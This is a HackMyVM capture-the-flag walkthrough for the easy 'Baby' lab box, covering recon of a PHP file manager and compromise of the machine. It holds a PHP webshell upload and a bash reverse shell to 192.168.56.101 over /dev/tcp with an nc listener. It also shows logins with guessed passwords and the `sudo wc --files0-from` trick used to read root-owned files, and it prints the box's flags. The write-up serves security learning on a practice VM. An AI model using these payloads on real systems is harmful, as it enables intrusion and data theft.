# Baby - HackMyVM

**Difficulty:** Easy

---

## Recon

### Request headers

```
GET / HTTP/1.1
Host: 192.168.56.102
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: keep-alive
Cookie: _sfm_xsrf=f24b94f5c0d0794445e13d0aa77c21e4
Upgrade-Insecure-Requests: 1
Priority: u=0, i
```

endpoint `/` sets cookie `_sfm_xsrf`

noted that the request accepts other content type. stated by `*/*` -> a wildcard that accepts other content types if the primary content types are not available.

an additional GET request tracked from the site.

```
GET /?&do=list&file= HTTP/1.1
Host: 192.168.56.102
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: application/json, text/javascript, */*; q=0.01
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
X-Requested-With: XMLHttpRequest
Connection: keep-alive
Referer: http://192.168.56.102/
Cookie: _sfm_xsrf=f24b94f5c0d0794445e13d0aa77c21e4
```

site uses JQuery as frontend framework.

after directory ffufing, we found that there are 2 endpoints live

- `index.php`: which is the main page
- `server-status`: came back with 403 forbidden

we might be able to do something with `/index.php?&do=list&file=` endpoint.

`http://192.168.56.102/index.php?=&do=list&file=flag.txt`

returns

```
{"error":{"code":404,"msg":"File or Directory Not Found"}}
```

printed on html

`http://192.168.56.102/index.php?=&file=/etc/passwd`

returns

```
{"error":{"code":403,"msg":"Forbidden"}}
```

---

## Foothold

the site seems to be a simple php file manager. i tried adding a payload.py containing `print("hello there")` and it has r+w permissions. it also has a create folder where it gives the folder rwx permission.

i created a payload.php with `<?php system($_GET['cmd']); ?>`, and uploaded it to the site.

`http://192.168.56.102/payload.php?cmd=id`

returns

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

RCE confirmed

uploaded shell.php with `<?php exec("/bin/bash -c 'bash -i >/dev/tcp/192.168.56.101/4444 0>&1'"); ?>` using the same technique.

setup a listener on 4444.

```
nc -lvnp 4444
```

reverse shell obtained! stabilize the shell

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## Lateral movement

/home consists of 3 user, aaa, bbb, ccc and no access to all. have yet to found the user flag.

checked /etc/passwd

```
www-data@Baby:/$ cat /etc/passwd
aaa:x:1001:1001:pa**wd -> root:/home/aaa:/bin/bash
bbb:x:1002:1002:,,,:/home/bbb:/bin/bash
ccc:x:1003:1003:,,,:/home/ccc:/bin/bash
```

we can see that the passwd for aaa is root.

```
su aaa
password: root
```

entered aaa! but still the flag is not found. su bbb and tried to just enter the password root. magically it worked and we entered bbb!

user.txt is found in bbb but it is owned by root and bbb has no access to sudo cat. im assuming we need to get root first then only we can get the user.txt with root.txt

---

## Linux PrivEsc

after checking `sudo -l` on all users we found that

```
aaa@Baby:~$ sudo -l
Matching Defaults entries for aaa on Baby:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User aaa may run the following commands on Baby:
    (ALL) NOPASSWD: /usr/bin/wc
```

```
bbb@Baby:~$ sudo -l
Matching Defaults entries for bbb on Baby:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User bbb may run the following commands on Baby:
    (ALL) NOPASSWD: /usr/bin/ls
```

```
ccc@Baby:~$ sudo -l
Matching Defaults entries for ccc on Baby:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User ccc may run the following commands on Baby:
    (ALL) NOPASSWD: /opt/ccc.sh
```

ccc.sh seems to do something abt ssh configs but we have no way of reading the file so we cant be sure of what is it actually doing.

instead, we have the permission to run wc as root. from GTFOBins, we can abuse wc to make it print the contents of a file from its error message

```
wc --files0-from /path/to/input-file
```

as aaa, `sudo wc --files0-from /home/bbb/user.txt`

```
wc: 'flag{user-b8694d827c0f13f22ed3bc610c19ec15}'$'\n': No such file or directory
```

user flag found!

now we need to locate the root.txt which must be inside root. as bbb user, lets make sure that the file is actuall in root

```
bbb@Baby:/$ sudo ls root
root.txt
```

flag location confirmed. now we use the same technique to get the root flag

```
aaa@Baby:/$ sudo wc --files0-from /root/root.txt
wc: 'flag{root-7ed9295c3bdb1aaf2b427b64942b40fb}'$'\n': No such file or directory
```

Box Pwned! paci paci paci
